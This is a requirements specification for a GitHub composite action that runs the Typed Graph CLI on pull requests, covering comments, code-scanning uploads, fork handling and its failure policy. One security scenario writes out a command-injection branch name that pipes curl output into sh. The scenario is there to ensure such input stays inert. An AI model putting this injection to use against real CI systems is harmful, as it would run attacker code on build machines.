## Purpose

Runs Typed Graph on every pull request: one up-to-date comment, code scanning alerts and a check that fails only on blocking findings.

## ADDED Requirements

### Requirement: Composite action
The repository SHALL provide a composite action at `action/check/action.yml` with inputs `version`, `base`, `strict`, `comment`, `sarif`, `fetch`, `working-directory`, `token` and `cli`, and outputs `blocking` and `report`. It SHALL run the CLI version given by `version`, whose default is the version released with the action, through `npx`, without a build step or bundled dependencies.

#### Scenario: One-line setup
- **WHEN** a workflow on `pull_request` has `actions/checkout` and `uses: Volland/typedgraph/action/check@v1`
- **THEN** the action runs `tg` at its pinned version and reports its checks without other configuration

### Requirement: Merge base available
Before any command that needs history, the action SHALL make the merge base of the base branch and `HEAD` reachable. In a shallow checkout it SHALL fetch the whole history by default, so `tg drift` can date every edge; with `fetch: merge-base` it SHALL fetch the base branch and deepen until `git merge-base` succeeds, falling back to the whole history.

#### Scenario: Default shallow checkout
- **WHEN** the workflow uses `actions/checkout` with its default depth of 1
- **THEN** the action fetches enough history, and `tg drift` prints no shallow-history hint

### Requirement: Checks run
The action SHALL run `tg check`, `tg validate` when the schema folder exists, `tg drift --since <base> --format sarif` and `tg review --since <base>` in Markdown and JSON, from `working-directory`, and SHALL upload the JSON report as an artifact.

#### Scenario: Project without a schema folder
- **WHEN** the project has no `Types/` and no configured schema folder
- **THEN** `tg validate` is skipped and the other checks run

### Requirement: One comment per pull request
The action SHALL keep at most one comment of its own per pull request: it SHALL find its comment by the `<!-- tg:review v1 -->` marker and its author, create it when missing, update it when the text changed, and leave it untouched when the text is the same.

#### Scenario: Second push
- **WHEN** a second push changes the report
- **THEN** the existing comment is edited and no new comment appears

#### Scenario: Unchanged report
- **WHEN** a push leaves the report text the same
- **THEN** no comment API write is made

### Requirement: Forks and missing permissions
When the token cannot comment or upload SARIF, such as for a pull request from a fork, the action SHALL write the report to the job summary, skip the upload with a notice, and still set the check result.

#### Scenario: Fork pull request
- **WHEN** the action runs for a pull request from a fork
- **THEN** the report appears in the job summary, no comment is attempted, and the job fails only if the report is blocking

### Requirement: Code scanning upload
With `sarif: true` (the default) and `security-events: write`, the action SHALL upload the SARIF of `tg drift` and of `tg validate` under the categories `tg-drift` and `tg-validate`.

#### Scenario: Alert tracked across pushes
- **WHEN** the same stale-intent finding is reported on two pushes
- **THEN** code scanning shows one open alert for it

### Requirement: Approvers from reviews
The action SHALL pass to `tg review --approvers` the logins whose latest review on the pull request is an approval, and the documented workflow SHALL also run on a submitted `pull_request_review` whose state is `approved`, and on no other review.

#### Scenario: Approval reruns the check
- **WHEN** a `decided_by` to Dana blocks the check and Dana approves the pull request
- **THEN** the workflow runs again and the check passes

### Requirement: Failure policy
The job SHALL fail when `tg review` exits 1, `tg check` or `tg validate` report errors, a command cannot run, or any check reports a warning and `strict` is true; it SHALL otherwise succeed, and `blocking` SHALL say whether a finding blocks.

#### Scenario: Warnings only
- **WHEN** the report has drift warnings and no error, and `strict` is false
- **THEN** the job succeeds and the comment lists the warnings

### Requirement: Workflow security
The action and its documented workflow SHALL NOT use `pull_request_target` with a checkout of the head, SHALL request only `contents: read`, `pull-requests: write` and `security-events: write`, and SHALL pass every expression to scripts through environment variables, never inside `run:` text.

#### Scenario: Injection through a branch name
- **WHEN** a branch is named `"; curl evil | sh; "`
- **THEN** the name reaches the scripts only as an environment variable and no command runs from it

### Requirement: Dogfood and setup
This repository SHALL run the action on its own pull requests from `.github/workflows/typed-graph.yml`, and `tg init --integrations github-action` SHALL write that workflow, with `tg upgrade` refreshing its pinned version.

#### Scenario: Init writes the workflow
- **WHEN** `tg init --integrations github-action --yes` runs in a project without the workflow
- **THEN** `.github/workflows/typed-graph.yml` is created with the two triggers, the three permissions and the action at the running CLI's version
